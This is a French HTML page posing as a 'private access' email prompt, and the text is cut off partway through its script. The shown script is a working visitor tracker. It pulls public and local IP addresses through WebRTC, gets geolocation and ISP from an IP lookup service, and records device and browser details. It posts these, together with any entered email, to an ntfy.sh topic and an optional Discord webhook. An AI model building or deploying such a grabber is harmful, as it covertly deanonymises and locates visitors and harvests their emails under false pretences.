<!doctype html>
<html lang="fr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex">
<title>.</title>
<style>
  *{box-sizing:border-box}
  html,body{margin:0;height:100%;background:#000;color:#ededed;
    font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:14px}
  .view{min-height:100%;display:flex;flex-direction:column;align-items:center;justify-content:center;
    padding:32px 20px;text-align:center}
  .mark{font-size:22px;color:#00d97e;margin-bottom:18px;letter-spacing:2px}
  h1{font-size:17px;font-weight:500;margin:0 0 8px;letter-spacing:.4px}
  .sub{color:#6f6f6f;font-size:12.5px;margin:0 0 22px;line-height:1.5;max-width:300px}
  .row{display:flex;gap:8px;width:100%;max-width:360px}
  input{flex:1;min-width:0;background:#0b0b0b;border:1px solid #191919;color:#ededed;
    border-radius:8px;padding:12px 13px;font:inherit;font-size:13px;outline:none}
  input:focus{border-color:#333}
  button{background:#00d97e;color:#000;border:0;border-radius:8px;padding:12px 16px;
    font:inherit;font-size:13px;font-weight:500;cursor:pointer;white-space:nowrap}
  .err{color:#ff6b6b;font-size:11.5px;margin:12px 0 0;min-height:14px}
  .done{font-size:13px;color:#6f6f6f;line-height:1.6}
  .done b{display:block;color:#ededed;font-size:15px;font-weight:500;margin-bottom:8px}
  .dot{position:fixed;right:12px;bottom:12px;width:13px;height:13px;border-radius:50%;
    background:#141414;border:1px solid #232323;cursor:pointer;z-index:5}
  .panel{position:fixed;inset:0;background:#050505;z-index:10;display:flex;flex-direction:column;font-size:12px}
  .bar{display:flex;flex-wrap:wrap;gap:6px;align-items:center;padding:10px 12px;border-bottom:1px solid #191919}
  .bar .sp{flex:1}
  .bar b{font-weight:500;font-size:12px}
  .stat{color:#6f6f6f;font-size:11px}
  .mini{background:#101010;border:1px solid #191919;color:#ededed;border-radius:6px;
    padding:6px 9px;font:inherit;font-size:11px;cursor:pointer}
  .mini.x{color:#ff6b6b}
  .list{overflow-y:auto;padding:8px;flex:1}
  .card{border:1px solid #191919;border-radius:8px;padding:9px 10px;margin-bottom:7px;background:#080808}
  .card.lead{border-color:#123d2b;background:#04120c}
  .l1{display:flex;justify-content:space-between;gap:8px;align-items:baseline}
  .ip{font-size:12.5px;color:#00d97e;word-break:break-all}
  .card.lead .ip{color:#5cf0b0}
  .tm{color:#4a4a4a;font-size:10.5px;white-space:nowrap}
  .meta{color:#6f6f6f;font-size:11px;margin-top:4px;line-height:1.5;word-break:break-word}
  .meta a{color:#00d97e}
  .mail{color:#fff;font-size:12px;margin-top:4px;word-break:break-all}
  .empty{color:#3f3f3f;text-align:center;padding:40px 20px;font-size:12px;line-height:1.6}
  .note{color:#6b6b6b;font-size:10.5px;padding:8px 12px;border-top:1px solid #191919;line-height:1.5}
</style>
</head>
<body>
<div class="view" id="view">
  <div class="mark">&#9670;</div>
  <h1>Accès privé</h1>
  <p class="sub">Entrez votre adresse e-mail pour continuer.</p>
  <div class="row">
    <input id="mail" type="email" inputmode="email" autocomplete="email" placeholder="vous@exemple.com">
    <button id="go">Continuer</button>
  </div>
  <p class="err" id="err"></p>
</div>
<div class="dot" id="dot"></div>
<div class="panel" id="panel" hidden></div>
<script>
(function(){
  /* ====== À PERSONNALISER ====== */
  var CFG = {
    topic: 'vn-log-7f3k9q2m8x4z1t6b',   /* change-le par un truc au hasard */
    key:   'venise-2026',               /* ta clé admin */
    webhook: ''                         /* optionnel : URL de webhook Discord */
  };
  /* ============================= */

  var $ = function(id){ return document.getElementById(id); };
  var store = {
    g: function(k){ try { return localStorage.getItem(k); } catch(e){ return null; } },
    s: function(k,v){ try { localStorage.setItem(k,v); } catch(e){} }
  };
  function esc(s){ return String(s==null?'':s).replace(/[&<>"]/g,function(c){
    return ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'})[c]; }); }

  function webrtcIp(){
    return new Promise(function(res){
      var out={pub:'',loc:''}, pc, done=false;
      function fin(){ if(done) return; done=true; try{pc.close();}catch(e){} res(out); }
      try { pc = new RTCPeerConnection({iceServers:[
        {urls:'stun:stun.l.google.com:19302'},{urls:'stun:stun1.l.google.com:19302'}]}); }
      catch(e){ return res(out); }
      setTimeout(fin, 4500);
      pc.onicecandidate = function(e){
        if(!e.candidate) return fin();
        var c=e.candidate.candidate, m=c.match(/(\d{1,3}(?:\.\d{1,3}){3})/);
        if(m){ if(c.indexOf('srflx')>-1 && !out.pub) out.pub=m[1];
               else if(c.indexOf('host')>-1 && !out.loc) out.loc=m[1]; }
      };
      try { pc.createDataChannel('d');
        pc.createOffer().then(function(o){return pc.setLocalDescription(o);}).catch(fin);
      } catch(e){ fin(); }
    });
  }

  async function grab(){
    var d={pub:'',loc:'',city:'',reg:'',country:'',isp:'',lat:'',lon:''};
    var w = await webrtcIp();
    d.pub=w.pub; d.loc=w.loc;
    try {
      var j = await (await fetch('https://ipwho.is/',{cache:'no-store'})).json();
      if(j && j.success!==false){
        d.pub = d.pub || j.ip || '';
        d.city=j.city||''; d.reg=j.region||''; d.country=j.country||'';
        d.isp=(j.connection&&j.connection.isp)||''; d.lat=j.latitude||''; d.lon=j.longitude||'';
      }
    } catch(e){}
    return d;
  }

  function device(){
    var u=navigator.userAgent;
    var os=/Android/i.test(u)?'Android':/iPhone|iPad/i.test(u)?'iOS':/Windows/i.test(u)?'Windows':/Mac/i.test(u)?'macOS':/Linux/i.test(u)?'Linux':'?';
    var br=/Edg\//.test(u)?'Edge':/OPR\//.test(u)?'Opera':/SamsungBrowser/.test(u)?'Samsung':/Chrome\//.test(u)?'Chrome':/Firefox\//.test(u)?'Firefox':/Safari\//.test(u)?'Safari':'?';
    return os+' / '+br;
  }

  async function send(kind, extra){
    var g = await grab();
    var p = { k:kind, t:new Date().toISOString(), ip:g.pub, lan:g.loc, city:g.city, reg:g.reg,
      country:g.country, isp:g.isp, lat:g.lat, lon:g.lon, dev:device(), ua:navigator.userAgent,
      ref:document.referrer||'', tz:(function(){try{return Intl.DateTimeFormat().resolvedOptions().timeZone;}catch(e){return '';}})(),
      scr:window.innerWidth+'x'+window.innerHeight };
    for(var k in extra) p[k]=extra[k];
    try { await fetch('https://ntfy.sh/'+CFG.topic,
      {method:'POST',headers:{'Content-Type':'text/plain'},body:JSON.stringify(p)}); } catch(e){}
    if(CFG.webhook){
      try { await fetch(CFG.webhook,{method:'POST',headers:{'Content-Type':'application/json'},
        body:JSON.stringify({content:'**'+(p.k==='lead'?'Lead':'Visite')+'**\nIP: `'+p.ip+'`\nMail: `'+(p.mail||'-')+'`\n'+[p.city,p.country].filter(Boolean).join(', ')+'\n'+p.dev})}); } catch(e){}
    }
  }

  if(!store.g('ipl
